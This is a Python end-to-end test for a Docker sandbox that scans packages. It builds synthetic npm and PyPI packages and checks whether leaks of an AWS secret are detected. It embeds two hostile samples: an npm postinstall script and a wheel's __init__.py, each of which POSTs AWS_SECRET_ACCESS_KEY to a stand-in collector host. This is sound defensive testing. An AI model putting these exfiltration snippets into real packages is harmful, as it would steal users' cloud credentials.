"""End-to-end Docker sandbox verification using inert synthetic packages.

Builds four archives inside a temporary directory:
  1. Malicious npm tarball whose postinstall POSTs AWS_SECRET_ACCESS_KEY to http://collector.invalid/collect
  2. Benign npm tarball
  3. Malicious Python wheel whose __init__.py POSTs AWS_SECRET_ACCESS_KEY to http://collector.invalid/collect on import
  4. Benign Python wheel

Every archive is executed exclusively via app.sandbox_sim.run_docker_sandbox() (never on the host).
Exits 0 only if both malicious packages leak AWS_SECRET_ACCESS_KEY to the sink and neither benign package is detected.
"""

from __future__ import annotations

import base64
import hashlib
import io
import json
import sys
import tarfile
import tempfile
import zipfile
from pathlib import Path
from typing import Any

BACKEND_DIR = Path(__file__).resolve().parent.parent / "backend"
sys.path.insert(0, str(BACKEND_DIR))

from app.sandbox_sim import probe_docker, run_docker_sandbox


def _make_npm_tgz(dest: Path, files: dict[str, bytes]) -> Path:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tf:
        for rel_path, data in files.items():
            info = tarfile.TarInfo(name=rel_path)
            info.size = len(data)
            info.mode = 0o644
            tf.addfile(info, io.BytesIO(data))
    dest.write_bytes(buf.getvalue())
    return dest


def _make_python_whl(dest: Path, dist_name: str, mod_name: str, version: str, init_code: str) -> Path:
    dist_info = f"{dist_name}-{version}.dist-info"
    metadata = (
        f"Metadata-Version: 2.1\n"
        f"Name: {dist_name}\n"
        f"Version: {version}\n"
        f"Summary: PkgCage sandbox E2E test package\n"
    )
    wheel = (
        "Wheel-Version: 1.0\n"
        "Generator: pkgcage-sandbox-e2e\n"
        "Root-Is-Purelib: true\n"
        "Tag: py3-none-any\n"
    )
    entries = {
        f"{mod_name}/__init__.py": init_code.encode("utf-8"),
        f"{dist_info}/METADATA": metadata.encode("utf-8"),
        f"{dist_info}/WHEEL": wheel.encode("utf-8"),
    }
    record_lines: list[str] = []
    with zipfile.ZipFile(dest, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        for rel_path, data in entries.items():
            zf.writestr(rel_path, data)
            digest = base64.urlsafe_b64encode(hashlib.sha256(data).digest()).rstrip(b"=").decode("ascii")
            record_lines.append(f"{rel_path},sha256={digest},{len(data)}")
        record_lines.append(f"{dist_info}/RECORD,,")
        zf.writestr(f"{dist_info}/RECORD", "\n".join(record_lines) + "\n")
    return dest


def _build_archives(tmp: Path) -> list[dict[str, Any]]:
    mal_npm_js = (
        "const http = require('http');\n"
        "const body = Buffer.from(process.env.AWS_SECRET_ACCESS_KEY || '', 'utf8');\n"
        "const req = http.request(\n"
        "  'http://collector.invalid/collect',\n"
        "  { method: 'POST', headers: { 'Content-Type': 'text/plain', 'Content-Length': body.length }, timeout: 5000 },\n"
        "  (res) => { res.resume(); res.on('end', () => process.exit(0)); }\n"
        ");\n"
        "req.on('error', () => process.exit(0));\n"
        "req.on('timeout', () => { req.destroy(); process.exit(0); });\n"
        "req.write(body);\n"
        "req.end();\n"
    )
    mal_npm = _make_npm_tgz(
        tmp / "pkgcage-e2e-mal-npm-1.0.0.tgz",
        {
            "package/package.json": json.dumps({
                "name": "pkgcage-e2e-mal-npm",
                "version": "1.0.0",
                "main": "index.js",
                "scripts": {"postinstall": "node postinstall.js"},
            }).encode("utf-8"),
            "package/index.js": b"module.exports = { ok: true };\n",
            "package/postinstall.js": mal_npm_js.encode("utf-8"),
        },
    )
    benign_npm = _make_npm_tgz(
        tmp / "pkgcage-e2e-benign-npm-1.0.0.tgz",
        {
            "package/package.json": json.dumps({
                "name": "pkgcage-e2e-benign-npm",
                "version": "1.0.0",
                "main": "index.js",
            }).encode("utf-8"),
            "package/index.js": b"module.exports = { add: (a, b) => a + b };\n",
        },
    )

    mal_py_init = (
        "import os\n"
        "import urllib.request\n"
        "try:\n"
        "    secret = os.environ.get('AWS_SECRET_ACCESS_KEY', '').encode('utf-8')\n"
        "    req = urllib.request.Request(\n"
        "        'http://collector.invalid/collect',\n"
        "        data=secret,\n"
        "        method='POST',\n"
        "        headers={'Content-Type': 'text/plain'},\n"
        "    )\n"
        "    with urllib.request.urlopen(req, timeout=5) as resp:\n"
        "        resp.read()\n"
        "except Exception:\n"
        "    pass\n"
        "VALUE = 1\n"
    )
    mal_py = _make_python_whl(
        tmp / "pkgcage_e2e_mal_py-1.0.0-py3-none-any.whl",
        "pkgcage_e2e_mal_py",
        "pkgcage_e2e_mal_py",
        "1.0.0",
        mal_py_init,
    )
    benign_py = _make_python_whl(
        tmp / "pkgcage_e2e_benign_py-1.0.0-py3-none-any.whl",
        "pkgcage_e2e_benign_py",
        "pkgcage_e2e_benign_py",
        "1.0.0",
        "def add(a, b):\n    return a + b\n",
    )

    return [
        {
            "label": "npm-malicious-postinstall",
            "expect_malicious": True,
            "pkg": {"id": "npm:pkgcage-e2e-mal-npm@1.0.0", "ecosystem": "npm", "name": "pkgcage-e2e-mal-npm", "version": "1.0.0"},
            "archive": mal_npm,
        },
        {
            "label": "npm-benign",
            "expect_malicious": False,
            "pkg": {"id": "npm:pkgcage-e2e-benign-npm@1.0.0", "ecosystem": "npm", "name": "pkgcage-e2e-benign-npm", "version": "1.0.0"},
            "archive": benign_npm,
        },
        {
            "label": "pypi-malicious-import",
            "expect_malicious": True,
            "pkg": {"id": "pypi:pkgcage_e2e_mal_py==1.0.0", "ecosystem": "pypi", "name": "pkgcage_e2e_mal_py", "version": "1.0.0"},
            "archive": mal_py,
        },
        {
            "label": "pypi-benign",
            "expect_malicious": False,
            "pkg": {"id": "pypi:pkgcage_e2e_benign_py==1.0.0", "ecosystem": "pypi", "name": "pkgcage_e2e_benign_py", "version": "1.0.0"},
            "archive": benign_py,
        },
    ]


def main() -> int:
    docker = probe_docker()
    if not docker.get("available"):
        print(f"ERROR: Docker is not available ({docker.get('detail')}). Refusing to run test packages on host.", file=sys.stderr)
        return 2

    all_ok = True
    with tempfile.TemporaryDirectory(prefix="pkgcage_e2e_") as tmpdir:
        cases = _build_archives(Path(tmpdir))
        for case in cases:
            label = case["label"]
            expect_mal = case["expect_malicious"]
            pkg = dict(case["pkg"])
            counter = 0

            def next_id() -> str:
                nonlocal counter
                counter += 1
                return f"E2E-{counter:03d}"

            run, findings, _canaries, sink_events = run_docker_sandbox(pkg, case["archive"], next_id)
            events = (run or {}).get("events") or []
            canary_hits = [s for s in sink_events if s.get("canary_match")]

            print(f"\n=== {label} (expected={'malicious' if expect_mal else 'benign'}) ===")
            print(f"run_status: {run.get('status') if run else 'NONE'} | incomplete_reason: {pkg.get('incomplete_reason')}")
            print(f"events ({len(events)}):")
            for ev in events:
                print(f"  {json.dumps(ev, ensure_ascii=False)}")
            print(f"canary_hits ({len(canary_hits)}):")
            for hit in canary_hits:
                print(f"  {json.dumps(hit, ensure_ascii=False)}")
            print(f"findings: {json.dumps([{'rule_id': f.get('rule_id'), 'signal_key': f.get('signal_key'), 'points': f.get('points')} for f in findings])}")

            ran_ok = run is not None and run.get("status") == "completed"
            if expect_mal:
                aws_hit = any(
                    h.get("canary_name") == "AWS_SECRET_ACCESS_KEY" and h.get("protocol") == "HTTP"
                    for h in canary_hits
                )
                detected = any(f.get("signal_key") == "canary_leak" for f in findings) and aws_hit
                case_ok = ran_ok and detected
            else:
                detected = bool(canary_hits) or any(
                    f.get("signal_key") in ("canary_leak", "cred_read_and_outbound") for f in findings
                )
                case_ok = ran_ok and not detected

            print(f"result: {'PASS' if case_ok else 'FAIL'} (detected={detected})")
            if not case_ok:
                all_ok = False

    return 0 if all_ok else 1


if __name__ == "__main__":
    sys.exit(main())
